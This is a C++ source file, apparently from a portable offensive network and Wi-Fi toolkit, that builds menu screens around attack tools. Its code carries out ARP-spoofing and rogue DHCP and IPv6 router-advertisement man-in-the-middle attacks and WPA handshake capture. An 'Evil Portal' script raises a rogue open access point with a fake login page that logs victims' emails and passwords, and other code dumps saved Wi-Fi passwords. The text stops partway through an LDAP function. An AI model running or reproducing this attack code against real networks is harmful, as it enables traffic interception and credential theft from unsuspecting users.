// Rogue DHCP: become a DHCP server on the active interface, handing clients a chosen
// gateway/DNS (redirect/MITM). Lease range derived from the interface's /24. Wraps dnsmasq.
Screen make_rogue_dhcp(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::NetRogueDhcp;
    if (Screen miss = offer_if_missing(vm, assets, tr("Rogue DHCP"), {"dnsmasq"})) return miss;
    if (st.name == "run") {
        const std::string gw = trim(st.arg);
        if (gw.empty() || !valid_host(gw))
            return make_info(vm, assets, tr("Rogue DHCP"),
                             "Enter the gateway/DNS IP to hand out (usually your own IP, e.g. 192.168.1.5).");
        if (Screen need = require_root_session(vm, assets, id, "run:" + st.arg); need) return need;
        std::string err;
        const auto route = platform::default_route_iface(err);
        if (route.name.empty())
            return make_info(vm, assets, tr("Rogue DHCP"),
                             "No active interface" + (err.empty() ? std::string() : ": " + err));
        const std::string cmd =
            "base=$(ip -o -4 addr show " + route.name +
            " | awk '{print $4}' | head -1 | cut -d/ -f1 | cut -d. -f1-3); "
            "[ -z \"$base\" ] && { echo 'no IPv4 on " + route.name + "'; exit 1; }; "
            "exec dnsmasq -d --bind-interfaces -i " + route.name + " -p 0 --dhcp-authoritative "
            "--log-dhcp --dhcp-range=${base}.100,${base}.200,1h --dhcp-option=3," + gw +
            " --dhcp-option=6," + gw;
        return make_run(vm, assets, tr("Rogue DHCP"),
                        root_stream_worker("rogue DHCP on " + route.name + " -> gw " + gw,
                                           {"/bin/bash", "-c", cmd}),
                        tool_help(id));
    }
    return ask_then(vm, assets, id, tr("Rogue DHCP"), tr("gateway/DNS IP to hand out"), "", "run");
}

// IPv6-RA MITM: advertise this host as the default IPv6 router (SLAAC) so IPv6 traffic
// routes through us. The "become the router" variant (fake_router6), not a flood.
Screen make_ipv6_ra_mitm(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::NetIpv6RaMitm;
    if (Screen miss = offer_if_missing(vm, assets, tr("IPv6-RA MITM"), {"fake_router6"})) return miss;
    auto is_prefix_ch = [](char c) {
        return (c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') || (c >= 'A' && c <= 'F') || c == ':' ||
               c == '/';
    };
    if (st.name == "run") {
        const std::string prefix = trim(st.arg);
        bool ok = !prefix.empty() && prefix.find(':') != std::string::npos;
        for (char c : prefix)
            if (!is_prefix_ch(c)) ok = false;
        if (!ok)
            return make_info(vm, assets, tr("IPv6-RA MITM"),
                             "Enter an IPv6 prefix to advertise, e.g. 2001:db8:1::/64.");
        if (Screen need = require_root_session(vm, assets, id, "run:" + st.arg); need) return need;
        const std::string bin = which_bin("fake_router6");
        std::string err;
        const auto route = platform::default_route_iface(err);
        if (route.name.empty())
            return make_info(vm, assets, tr("IPv6-RA MITM"),
                             "No active interface" + (err.empty() ? std::string() : ": " + err));
        return make_run(vm, assets, tr("IPv6-RA MITM"),
                        root_stream_worker("fake_router6 on " + route.name, {bin, route.name, prefix}),
                        tool_help(id));
    }
    return ask_then(vm, assets, id, tr("IPv6-RA MITM"), "IPv6 prefix e.g. 2001:db8:1::/64", "", "run");
}

// Network Hijacking: ARP MITM a victim <-> gateway with IP forwarding on (intercept,
// not cut). Wraps arpspoof (dsniff).
Screen make_arp_mitm(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::NetArpMitm;
    if (Screen miss = offer_if_missing(vm, assets, tr("Network Hijack"), {"arpspoof"})) return miss;
    if (st.name == "run") {
        const std::string target = trim(st.arg);
        if (target.empty() || !valid_host(target)) return make_info(vm, assets, tr("Network Hijack"), "Enter the victim IP.");
        if (Screen need = require_root_session(vm, assets, id, "run:" + st.arg); need) return need;
        std::string err;
        const auto route = platform::default_route_iface(err);
        if (route.name.empty() || route.gateway.empty())
            return make_info(vm, assets, tr("Network Hijack"),
                             "No default gateway" + (err.empty() ? std::string() : ": " + err));
        const std::string cmd = "sysctl -w net.ipv4.ip_forward=1 >/dev/null; exec arpspoof -i " +
                                route.name + " -t " + target + " -r " + route.gateway;
        return make_run(vm, assets, tr("Network Hijack"),
                        root_stream_worker("MITM " + target + " <-> " + route.gateway, {"/bin/sh", "-c", cmd}), tool_help(id));
    }
    return ask_then(vm, assets, id, tr("Network Hijack"), tr("victim IP"), "", "run");
}

// Reverse TCP Tunnel: expose a device-local port on a remote host via ssh -R.
// Key-based auth only (BatchMode); runs under the elevated session's ssh config.
Screen make_reverse_tunnel(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::NetReverseTunnel;
    if (Screen miss = offer_if_missing(vm, assets, tr("Reverse Tunnel"), {"ssh"})) return miss;
    if (st.name == "run") {
        std::vector<std::string> tok;
        {
            std::string cur;
            for (char c : trim(st.arg)) {
                if (c == ' ') {
                    if (!cur.empty()) { tok.push_back(cur); cur.clear(); }
                } else cur.push_back(c);
            }
            if (!cur.empty()) tok.push_back(cur);
        }
        if (tok.size() != 3)
            return make_info(vm, assets, tr("Reverse Tunnel"),
                             "Enter: user@host remote_port local_port  (e.g. me@1.2.3.4 8022 22).");
        const std::string dest = tok[0];
        const std::string rport = tok[1], lport = tok[2];
        if (dest.find('@') == std::string::npos)
            return make_info(vm, assets, tr("Reverse Tunnel"), "Destination must be user@host.");
        for (const auto& p : {rport, lport})
            for (char c : p)
                if (c < '0' || c > '9') return make_info(vm, assets, tr("Reverse Tunnel"), "Ports must be numeric.");
        if (Screen need = require_root_session(vm, assets, id, "run:" + st.arg); need) return need;
        const std::string fwd = rport + ":localhost:" + lport;
        return make_run(vm, assets, tr("Reverse Tunnel"),
                        root_stream_worker("ssh -R " + fwd + " -> " + dest,
                                           {"ssh", "-N", "-o", "BatchMode=yes", "-o",
                                            "StrictHostKeyChecking=accept-new", "-o",
                                            "ExitOnForwardFailure=yes", "-R", fwd, dest}), tool_help(id));
    }
    return ask_then(vm, assets, id, tr("Reverse Tunnel"), "user@host rport lport (e.g. me@1.2.3.4 8022 22)", "", "run");
}

// Change MAC: set the active interface's MAC (random locally-administered, or a given
// MAC) via ip link. No external dependency.
Screen make_change_mac(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::WifiChangeMac;
    auto is_hex = [](char c) {
        return (c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') || (c >= 'A' && c <= 'F');
    };
    if (st.name == "run") {
        const std::string a = trim(st.arg);
        if (Screen need = require_root_session(vm, assets, id, "run:" + st.arg); need) return need;
        std::string err;
        const auto r = platform::default_route_iface(err);
        if (r.name.empty())
            return make_info(vm, assets, tr("Change MAC"),
                             "No active interface" + (err.empty() ? std::string() : ": " + err));
        const bool random = (a.empty() || a == "r" || a == "random");
        std::string macexpr;
        if (random) {
            macexpr = "$(printf '02:%02x:%02x:%02x:%02x:%02x' $((RANDOM%256)) $((RANDOM%256)) "
                      "$((RANDOM%256)) $((RANDOM%256)) $((RANDOM%256)))";
        } else {
            bool ok = (a.size() == 17);
            for (size_t i = 0; ok && i < a.size(); ++i) ok = (i % 3 == 2) ? (a[i] == ':') : is_hex(a[i]);
            if (!ok) return make_info(vm, assets, tr("Change MAC"), "Enter 'random' or a MAC like 02:11:22:33:44:55.");
            macexpr = a;
        }
        const std::string cmd = "M=\"" + macexpr + "\"; ip link set dev " + r.name + " down && ip link set dev " +
                                r.name + " address \"$M\" && ip link set dev " + r.name +
                                " up && ip -o link show " + r.name + " | grep -o 'link/ether [0-9a-f:]*'";
        return make_run(vm, assets, tr("Change MAC"),
                        root_stream_worker("setting MAC on " + r.name, {"/bin/bash", "-c", cmd}), tool_help(id));
    }
    return ask_then(vm, assets, id, tr("Change MAC"), tr("'random' or a MAC"), "random", "run");
}

// Live sniffer that tees tcpdump lines to log_path (for on-device View later).
Worker sniffer_capture_worker(std::string status_text, std::string log_path, std::string mon_iface,
                              std::vector<std::string> tcpdump_argv) {
    return [status_text, log_path, mon_iface, tcpdump_argv](Cancel& cancel, const Log& log,
                                                            const Status& status) {
        std::ofstream out(log_path, std::ios::binary | std::ios::trunc);
        auto tee = [&](const std::string& line) {
            const std::string p = printable(line);
            log(p);
            if (out) out << p << '\n';
        };

        auto run_dump = [&](std::vector<std::string> argv) {
            std::string err;
            const bool ok = platform::run_root_stream(
                argv, [&cancel]() { return cancel.load(); },
                [&tee](const std::string& line) { tee(line); }, err);
            if (!ok) {
                tee(err.empty() ? "could not start" : err);
                status("error");
                return;
            }
            status(cancel ? "stopped" : "finished");
        };

        if (!mon_iface.empty()) {
            platform::WifiMonitorSession hold;
            std::string err;
            if (!hold.start(mon_iface, err, platform::WifiMonitorSession::Mode::Hold)) {
                tee(err.empty() ? "monitor helper failed" : err);
                status("error");
                return;
            }
            const std::string cap = hold.capture_ifname().empty() ? mon_iface : hold.capture_ifname();
            status(status_text + "  (" + cap + ")");
            tee("monitor on " + cap);
            std::vector<std::string> argv = tcpdump_argv;
            bool have_i = false;
            for (size_t i = 0; i + 1 < argv.size(); ++i) {
                if (argv[i] == "-i") {
                    argv[i + 1] = cap;
                    have_i = true;
                    break;
                }
            }
            if (!have_i) {
                argv.insert(argv.begin() + 1, "-i");
                argv.insert(argv.begin() + 2, cap);
            }
            run_dump(std::move(argv));
            hold.stop();
            return;
        }
        status(status_text);
        run_dump(tcpdump_argv);
    };
}

bool sniffer_log_has_packets(const std::string& path) {
    std::ifstream in(path);
    if (!in) return false;
    std::string line;
    while (std::getline(in, line)) {
        if (line.empty()) continue;
        if (line.rfind("monitor on ", 0) == 0) continue;
        if (line.rfind("could not", 0) == 0) continue;
        if (line.rfind("monitor helper", 0) == 0) continue;
        return true;
    }
    return false;
}

// Sniffer: Capture (live tcpdump + save prompt) / View (on-device saved logs).
Screen make_wifi_sniffer(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::WifiSniffer;
    const std::string dir = captures_dir();

    if (st.name == "view") {
        std::vector<std::string> names;
        std::error_code ec;
        fs::create_directories(dir, ec);
        for (const auto& de : fs::directory_iterator(dir, ec)) {
            std::error_code e2;
            if (!de.is_regular_file(e2)) continue;
            const std::string n = de.path().filename().string();
            if (n.rfind("sniff-", 0) != 0) continue;
            if (de.path().extension() != ".txt") continue;
            if (safe_file_name(n)) names.push_back(n);
        }
        std::sort(names.begin(), names.end());
        std::reverse(names.begin(), names.end()); // newest first (timestamp names)
        std::vector<MenuEntry> e;
        for (const auto& n : names) e.push_back(stage_entry(vm, id, n, "open", n));
        if (e.empty()) e.push_back({"No saved captures yet", [&vm]() { vm.go_back(); }});
        return make_options(vm, assets, tr("Sniffer captures"), std::move(e));
    }

    if (st.name == "open") {
        if (!safe_file_name(st.arg) || st.arg.rfind("sniff-", 0) != 0)
            return make_info(vm, assets, tr("Sniffer"), "Bad capture name");
        const std::string path = (fs::path(dir) / st.arg).string();
        const std::string text = read_text_file(path);
        if (text.empty()) return make_info(vm, assets, st.arg, "(empty file)");
        std::vector<std::string> lines = split_lines(text);
        if (lines.size() > 2000) lines.resize(2000);
        return make_results(vm, assets, st.arg, std::move(lines));
    }

    if (st.name == "saveask") {
        const std::string tmp = st.arg;
        return make_options(vm, assets, tr("Save capture?"),
                            {{tr("Save..."), [&vm, id, tmp]() { nav(vm, id, "savename", tmp); }},
                             {tr("Discard"), [&vm, id, tmp]() {
                                  std::error_code ec;
                                  fs::remove(tmp, ec);
                                  nav(vm, id, "");
                              }}});
    }

    if (st.name == "savename") {
        const std::string tmp = st.arg;
        return make_prompt(
            vm, assets, "Save as", "name (letters, digits, - _)", "sniff-" + timestamp_name(),
            [&vm, id, tmp](const std::string& v) {
                std::string name = trim(v);
                if (name.rfind("sniff-", 0) != 0) name = "sniff-" + name;
                if (name.size() < 7) name = "sniff-" + timestamp_name();
                if (name.size() > 4 && name.substr(name.size() - 4) == ".txt") name.resize(name.size() - 4);
                for (char& c : name) {
                    if (!(std::isalnum(static_cast<unsigned char>(c)) || c == '-' || c == '_')) c = '_';
                }
                if (!safe_file_name(name + ".txt")) {
                    nav_info(vm, "Invalid name");
                    return;
                }
                std::error_code ec;
                fs::create_directories(captures_dir(), ec);
                const std::string dest = (fs::path(captures_dir()) / (name + ".txt")).string();
                fs::copy_file(tmp, dest, fs::copy_options::overwrite_existing, ec);
                fs::remove(tmp, ec);
                if (ec) {
                    nav_info(vm, "Save failed: " + ec.message());
                    return;
                }
                nav(vm, id, "open", name + ".txt");
            });
    }

    if (st.name == "capture") {
        if (Screen miss = offer_if_missing(vm, assets, tr("Sniffer"), {"tcpdump"})) return miss;
        if (Screen need = require_root_session(vm, assets, id, "capture"); need) return need;
        const std::string bin = which_bin("tcpdump");
        const std::string tmp = "/tmp/kvxputerzero-sniff-" + timestamp_name() + ".txt";
        auto after = [&vm, id, tmp](bool /*cancelled*/) -> bool {
            if (sniffer_log_has_packets(tmp)) {
                nav(vm, id, "saveask", tmp);
                return true; // keep saveask; Esc/back must not go_back past it
            }
            std::error_code ec;
            fs::remove(tmp, ec);
            return false;
        };
        if (monitor_adapter_selected()) {
            if (!platform::net_helpers_ready()) return ask_net_caps(vm, assets, id, "capture");
            const std::string mon = platform::load_monitor_iface();
            return make_run(vm, assets, tr("Sniffer"),
                            sniffer_capture_worker("802.11 sniffer", tmp, mon,
                                                   {bin, "-l", "-e", "-n", "-i", mon}),
                            after);
        }
        std::string err;
        const auto r = platform::default_route_iface(err);
        if (r.name.empty()) return make_info(vm, assets, tr("Sniffer"), "No interface available.");
        return make_run(vm, assets, tr("Sniffer"),
                        sniffer_capture_worker("traffic on " + r.name + " (no monitor adapter)", tmp, "",
                                               {bin, "-l", "-n", "-i", r.name}),
                        after);
    }

    std::vector<MenuEntry> e;
    e.push_back(stage_entry(vm, id, tr("Capture"), "capture"));
    e.push_back(stage_entry(vm, id, tr("View"), "view"));
    return make_options(vm, assets, tr("Sniffer"), std::move(e));
}

// Handshake / PMKID capture: hcxdumptool on the monitor adapter -> hashcat 22000.
// Monitor-adapter-gated. Captures land in ~/kvxputer/wifi/captures.
Screen make_wifi_handshake(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::WifiHandshake;
    if (Screen ask = confirm_start(vm, id, assets, tr("Handshake / PMKID"), st); ask) return ask;
    if (!monitor_adapter_selected())
        return make_info(vm, assets, tr("Handshake / PMKID"),
                         "Select a USB monitor adapter first (WiFi -> Monitor adapter). 802.11 "
                         "capture needs monitor mode.");
    if (Screen miss = offer_if_missing(vm, assets, tr("Handshake / PMKID"), {"hcxdumptool"})) return miss;
    if (Screen need = require_root_session(vm, assets, id, st.name); need) return need;
    if (!platform::net_helpers_ready()) return ask_net_caps(vm, assets, id, st.name);
    const std::string mon = platform::load_monitor_iface();
    std::error_code ec;
    const std::string capdir = tools::data_dir("wifi") + "/captures";
    fs::create_directories(capdir, ec);
    const std::string file = capdir + "/wpa-" + timestamp_name() + ".pcapng";
    // monitor_tcpdump_worker holds the adapter in monitor mode (modern hcxdumptool no
    // longer sets it itself) and runs the given command on the held capture iface.
    return make_run(vm, assets, tr("Handshake / PMKID"),
                    monitor_tcpdump_worker("capture -> " + file, mon,
                                           // listen only: hcxdumptool otherwise sends deauth/assoc/beacon frames
                                           {which_bin("hcxdumptool"), "-i", mon, "-w", file,
                                            "--disable_deauthentication", "--disable_association", "--disable_reassociation", "--disable_proberequest", "--disable_beacon"}),
                    tool_help(id));
}

// Build the Evil Portal orchestration script: open rogue AP (hostapd) + DHCP/wildcard
// DNS (dnsmasq) + a captive login page that logs posted credentials (python3). The
// foreground `tail -f` streams captures to the screen; the trap + process-group kill
// tears everything down on Esc. iface/ssid are injected as pre-validated bash vars.
std::string build_evil_portal_script(const std::string& iface, const std::string& ssid,
                                     const std::string& frontend) {
    std::string s = "IFACE=\"" + iface + "\"\nSSID=\"" + ssid + "\"\nFRONTEND=\"" + frontend + "\"\n";
    s += R"SH(set +e
DIR=/tmp/kvxputerzero-evilportal
AP_IP=10.0.0.1
mkdir -p "$DIR"
cleanup(){ pkill -P $$ 2>/dev/null; ip addr flush dev "$IFACE" 2>/dev/null; }
trap cleanup EXIT INT TERM
ip link set "$IFACE" down 2>/dev/null
ip addr flush dev "$IFACE" 2>/dev/null
ip link set "$IFACE" up 2>/dev/null
ip addr add "$AP_IP/24" dev "$IFACE" 2>/dev/null
cat > "$DIR/hostapd.conf" <<EOF
interface=$IFACE
driver=nl80211
ssid=$SSID
hw_mode=g
channel=6
EOF
cat > "$DIR/dnsmasq.conf" <<EOF
interface=$IFACE
bind-interfaces
dhcp-range=10.0.0.10,10.0.0.250,12h
dhcp-option=3,$AP_IP
dhcp-option=6,$AP_IP
address=/#/$AP_IP
EOF
cat > "$DIR/portal.py" <<'PYEOF'
import http.server,urllib.parse,datetime,os
D=os.path.dirname(os.path.abspath(__file__))
DEFAULT=b"<!doctype html><html><head><meta name=viewport content='width=device-width,initial-scale=1'><title>WiFi Login</title></head><body style='font-family:sans-serif;max-width:360px;margin:40px auto'><h2>WiFi Login</h2><form method=POST action=/login><p>Email<br><input name=email style='width:100%'></p><p>Password<br><input name=password type=password style='width:100%'></p><button>Connect</button></form></body></html>"
_f=os.environ.get('KVX_PORTAL_FRONTEND','')
try:
 PAGE=open(_f,'rb').read() if (_f and os.path.isfile(_f)) else DEFAULT
except Exception:
 PAGE=DEFAULT
class H(http.server.BaseHTTPRequestHandler):
 def _p(self,b=PAGE,c=200):
  self.send_response(c);self.send_header('Content-Type','text/html');self.send_header('Content-Length',str(len(b)));self.end_headers();self.wfile.write(b)
 def do_GET(self):self._p()
 def do_POST(self):
  n=int(self.headers.get('Content-Length',0));d=self.rfile.read(n).decode('utf-8','replace')
  f={k:v[0] for k,v in urllib.parse.parse_qs(d).items()}
  line=datetime.datetime.now().strftime('%H:%M:%S')+' CRED '+str(f)
  open(os.path.join(D,'creds.log'),'a').write(line+'\n');print(line,flush=True)
  self._p(b"<html><body>Connecting...</body></html>")
 def log_message(self,*a):pass
http.server.HTTPServer(('0.0.0.0',80),H).serve_forever()
PYEOF
: > "$DIR/creds.log"
hostapd "$DIR/hostapd.conf" >"$DIR/hostapd.log" 2>&1 &
HPID=$!
sleep 2
if ! kill -0 "$HPID" 2>/dev/null; then echo "hostapd failed (adapter may not support AP mode):"; cat "$DIR/hostapd.log"; exit 1; fi
dnsmasq -C "$DIR/dnsmasq.conf" -d >"$DIR/dnsmasq.log" 2>&1 &
export KVX_PORTAL_FRONTEND="$FRONTEND"
python3 "$DIR/portal.py" &
echo "Evil Portal up: SSID '$SSID' on $IFACE ($AP_IP)."
echo "Captures -> $DIR/creds.log. Waiting for credentials (Esc to stop)..."
tail -n +1 -f "$DIR/creds.log"
)SH";
    return s;
}

// Evil Portal: rogue open AP with a captive login page that harvests credentials.
// Needs root, hostapd/dnsmasq/python3, and an AP-capable Wi-Fi adapter.
Screen make_evil_portal(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::WifiEvilPortal;
    if (Screen miss = offer_if_missing(vm, assets, tr("Evil Portal"), {"hostapd", "dnsmasq", "python3"}))
        return miss;
    const std::string portals_dir = ensure_subdir("portals");
    // Shell-safe filename: safe_file_name + a strict charset (the name is embedded in the
    // launch script and served as the captive page).
    auto name_safe = [](const std::string& n) {
        if (!safe_file_name(n)) return false;
        for (unsigned char c : n)
            if (!(std::isalnum(c) || c == '.' || c == '_' || c == '-')) return false;
        return true;
    };

    if (st.name == "run") {
        // arg = "<frontend-file>\n<ssid>"  (frontend empty => built-in page)
        const std::string& a = st.arg;
        const auto nl = a.find('\n');
        const std::string frontend = (nl == std::string::npos) ? std::string() : a.substr(0, nl);
        const std::string ssid = trim((nl == std::string::npos) ? a : a.substr(nl + 1));
        if (ssid.empty()) return make_info(vm, assets, tr("Evil Portal"), "Enter an SSID for the rogue AP.");
        if (ssid.size() > 32) return make_info(vm, assets, tr("Evil Portal"), "SSID must be 32 characters or fewer.");
        for (char c : ssid) {
            const bool ok = (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9') ||
                            c == ' ' || c == '-' || c == '_' || c == '.';
            if (!ok) return make_info(vm, assets, tr("Evil Portal"), "SSID: letters, digits, space, - _ . only.");
        }
        if (!frontend.empty() && !name_safe(frontend))
            return make_info(vm, assets, tr("Evil Portal"), "Frontend file name has unsupported characters.");
        if (Screen need = require_root_session(vm, assets, id, "run:" + st.arg); need) return need;
        std::string iface;
        if (monitor_adapter_selected()) {
            iface = platform::load_monitor_iface();
        } else {
            std::string err;
            iface = platform::default_route_iface(err).name;
        }
        if (iface.empty())
            return make_info(vm, assets, tr("Evil Portal"),
                             "No Wi-Fi interface available. Select an AP-capable adapter in "
                             "WiFi -> Monitor adapter.");
        const std::string frontend_path = frontend.empty() ? std::string() : (portals_dir + "/" + frontend);
        return make_run(vm, assets, tr("Evil Portal"),
                        root_stream_worker("AP '" + ssid + "' on " + iface,
                                           {"/bin/bash", "-c",
                                            build_evil_portal_script(iface, ssid, frontend_path)}),
                        tool_help(id));
    }

    if (st.name == "ssid") {
        const std::string frontend = st.arg;  // carried frontend file ("" = built-in)
        return make_prompt(vm, assets, tr("Evil Portal"), tr("rogue AP SSID"), "",
                           [&vm, id, frontend](const std::string& ssid) {
                               nav(vm, id, "run", frontend + "\n" + trim(ssid));
                           });
    }

    // Initial: pick the portal frontend from the portals/ folder (drop .html files there),
    // or use the built-in login page.
    std::vector<MenuEntry> e;
    e.push_back(stage_entry(vm, id, tr("Built-in login page"), "ssid", ""));
    std::error_code ec;
    for (const auto& de : fs::directory_iterator(portals_dir, ec)) {
        std::error_code ec2;
        if (!de.is_regular_file(ec2)) continue;
        const std::string n = de.path().filename().string();
        if (name_safe(n)) e.push_back(stage_entry(vm, id, n, "ssid", n));
    }
    e.push_back({sfmt(tr("(drop .html in %s)"), portals_dir.c_str()), [&vm]() { vm.go_back(); }});
    return make_options(vm, assets, tr("Portal frontend"), std::move(e));
}

// WiFi Pass Recovery: list this device's saved Wi-Fi networks and their PSKs
// (NetworkManager). Reads local stored secrets; needs root.
Screen make_pass_recovery(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::WifiPassRecovery;
    if (Screen ask = confirm_start(vm, id, assets, tr("Pass Recovery"), st, tr("Show saved Wi-Fi passwords")); ask) return ask;
    if (Screen need = require_root_session(vm, assets, id, st.name); need) return need;
    std::string cmd;
    if (!which_bin("nmcli").empty()) {
        cmd = "nmcli -t -f NAME,TYPE connection show | awk -F: '$2 ~ /wireless/ {print $1}' | "
              "while IFS= read -r n; do "
              "psk=$(nmcli -s -g 802-11-wireless-security.psk connection show \"$n\" 2>/dev/null); "
              "printf '%s : %s\\n' \"$n\" \"${psk:-(open/none)}\"; done; echo '(done)'";
    } else {
        cmd = "for f in /etc/NetworkManager/system-connections/*; do [ -f \"$f\" ] || continue; "
              "s=$(grep -a '^ssid=' \"$f\" | head -1 | cut -d= -f2); "
              "p=$(grep -a '^psk=' \"$f\" | head -1 | cut -d= -f2); "
              "printf '%s : %s\\n' \"${s:-$f}\" \"${p:-(open/none)}\"; done; echo '(done)'";
    }
    return make_run(vm, assets, tr("WiFi Pass Recovery"),
                    root_stream_worker("reading saved networks", {"/bin/bash", "-c", cmd}), tool_help(id));
}

// Probes: hold monitor mode, then tcpdump probe-requests on the capture iface.
Screen make_wifi_probes(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::WifiProbes;
    if (!monitor_adapter_selected())
        return make_info(vm, assets, tr("Probes"),
                         "Select a USB monitor adapter first (WiFi -> Monitor adapter). Probe-request "
                         "capture needs monitor mode.");
    if (Screen miss = offer_if_missing(vm, assets, tr("Probes"), {"tcpdump"})) return miss;
    if (Screen need = require_root_session(vm, assets, id, st.name); need) return need;
    if (!platform::net_helpers_ready()) return ask_net_caps(vm, assets, id, st.name);
    const std::string bin = which_bin("tcpdump");
    const std::string mon = platform::load_monitor_iface();
    return make_run(vm, assets, tr("Probes"),
                    monitor_tcpdump_worker("probe requests", mon,
                                           {bin, "-l", "-e", "-n", "-i", mon, "type", "mgt", "subtype",
                                            "probe-req"}),
                    tool_help(id));
}

Screen make_kvxgotchi(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::WifiKvxgotchi;
    if (Screen ask = confirm_start(vm, id, assets, "Kvxgotchi", st); ask) return ask;
    if (!monitor_adapter_selected())
        return make_info(vm, assets, "Kvxgotchi",
                         tr("Select a USB monitor adapter first (WiFi > Monitor adapter). Passive WPA "
                            "harvesting needs monitor mode."));
    if (Screen miss = offer_if_missing(vm, assets, "Kvxgotchi", {"hcxdumptool"})) return miss;
    if (Screen need = require_root_session(vm, assets, id, st.name); need) return need;
    if (!platform::net_helpers_ready()) return ask_net_caps(vm, assets, id, st.name);
    return std::make_unique<screen::KvxgotchiScreen>(vm, assets, platform::load_monitor_iface(),
                                                     which_bin("hcxdumptool"), st.name == "resume");
}

// iBeacon: advertise an Apple iBeacon frame via BlueZ mgmt (btmgmt). The advertising
// instance lives in the controller; registered on entry, removed on Esc.
// Lowest Bluetooth controller index present (hciN under /sys/class/bluetooth).
// Falls back to 0 when none can be read, so the behaviour is unchanged on a
// single-controller device but a non-hci0 controller now works too.
std::string first_bt_index() {
    int best = -1;
    std::error_code ec;
    for (const auto& de : fs::directory_iterator("/sys/class/bluetooth", ec)) {
        const std::string n = de.path().filename().string();
        if (n.rfind("hci", 0) != 0) continue;
        char* end = nullptr;
        const long idx = std::strtol(n.c_str() + 3, &end, 10);
        if (end && *end == '\0' && idx >= 0 && (best < 0 || idx < best)) best = static_cast<int>(idx);
    }
    return std::to_string(best < 0 ? 0 : best);
}

Worker ibeacon_worker(std::string advhex, std::string label) {
    return [advhex, label](Cancel& cancel, const Log& log, const Status& status) {
        std::string out, err;
        status("starting advertisement...");
        const std::string idx = first_bt_index();
        platform::sudo_exec({"btmgmt", "--index", idx, "power", "on"}, out, err);
        platform::sudo_exec({"btmgmt", "--index", idx, "le", "on"}, out, err);
        if (!platform::sudo_exec({"btmgmt", "--index", idx, "add-adv", "-d", advhex, "1"}, out, err)) {
            log("add-adv failed: " + (err.empty() ? out : err));
            status("error");
            return;
        }
        log("iBeacon advertising: " + label);
        status("advertising... (Esc to stop)");
        while (!cancel) sleep_cancel(cancel, 500);
        std::string o2, e2;
        platform::sudo_exec({"btmgmt", "--index", idx, "rm-adv", "1"}, o2, e2);
        log("advertisement removed.");
        status("stopped");
    };
}

Screen make_ibeacon(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::BleIBeacon;
    if (Screen miss = offer_if_missing(vm, assets, "iBeacon", {"btmgmt"})) return miss;
    if (st.name == "run") {
        // Parse "uuid [major] [minor]"; uuid = 32 hex, major/minor default 0 (0..65535).
        std::vector<std::string> tok;
        std::string cur;
        for (char c : trim(st.arg)) {
            if (c == ' ') { if (!cur.empty()) { tok.push_back(cur); cur.clear(); } }
            else cur.push_back(c);
        }
        if (!cur.empty()) tok.push_back(cur);
        std::string uuid = tok.empty() ? std::string() : tok[0];
        bool uuid_ok = uuid.size() == 32;
        for (char c : uuid)
            if (!std::isxdigit(static_cast<unsigned char>(c))) uuid_ok = false;
        if (!uuid_ok)
            return make_info(vm, assets, "iBeacon",
                             "Enter a 32-hex UUID, then optional major minor.\n\n"
                             "e.g. e2c56db5dffb48d2b060d0f5a71096e0 0 0");
        const long major = tok.size() > 1 ? std::strtol(tok[1].c_str(), nullptr, 10) : 0;
        const long minor = tok.size() > 2 ? std::strtol(tok[2].c_str(), nullptr, 10) : 0;
        if (major < 0 || major > 65535 || minor < 0 || minor > 65535)
            return make_info(vm, assets, "iBeacon", "major and minor must be 0..65535.");
        if (Screen need = require_root_session(vm, assets, id, "run:" + st.arg); need) return need;
        if (Screen need = require_ble_radio(vm, assets, id, "run:" + st.arg); need) return need;
        char mm[5], nn[5];
        std::snprintf(mm, sizeof(mm), "%04lx", major);
        std::snprintf(nn, sizeof(nn), "%04lx", minor);
        // Flags AD (020106) + Apple manufacturer iBeacon prefix + UUID + major/minor/tx(c5).
        const std::string advhex = "020106" "1aff4c000215" + uuid + mm + nn + "c5";
        return make_run(vm, assets, "iBeacon",
                        ibeacon_worker(advhex, sfmt("UUID %s major %ld minor %ld", uuid.c_str(), major, minor)),
                        tool_help(id));
    }
    return ask_then(vm, assets, id, "iBeacon", "uuid [major] [minor]",
                    "e2c56db5dffb48d2b060d0f5a71096e0 0 0", "run");
}

Screen make_sip_options(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::SipOptions;
    if (st.name == "run") {
        const std::string host = trim(st.arg);
        return make_run(vm, assets, "SIP OPTIONS", [host](Cancel& cancel, const Log& log, const Status&) {
            if (host.empty() || !valid_host(host)) {
                log("bad host");
                return;
            }
            const auto r = platform::sip_options(host, 2000, cancel_ptr(cancel));
            if (!r.ok) log(r.error.empty() ? "SIP failed" : r.error);
            else log(r.status_line.empty() ? "no reply" : r.status_line);
        });
    }
    return ask_then(vm, assets, id, "SIP OPTIONS", tr("host IP"), default_gateway_hint(), "run");
}

Screen make_ldap_read(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::LdapRead;
    // Stages: ask_host -> ask_base -> ask_bind -> ask_pw -> run with host|base|bind|pw
    if (st.name == "ask_base") {
        return make_prompt(vm, assets, "LDAP base DN", "base DN", "dc=local,dc=lan",
                           [&vm, id, host = st.arg](const std::string& v) {
                               nav(vm, id, "ask_bind", host + "|" + trim(v));
                           });
    }
    if (st.name == "ask_bind") {
        return make_prompt(vm, assets, "LDAP bind DN", "empty = anonymous", "",
                           [&vm, id, prev = st.arg](const std::string& v) {
                               const std::string bind = trim(v);
                               if (bind.empty()) nav(vm, id, "run", prev + "||");
                               else nav(vm, id, "ask_pw", prev + "|" + bind);
                           });
    }
    if (st.name == "ask_pw") {
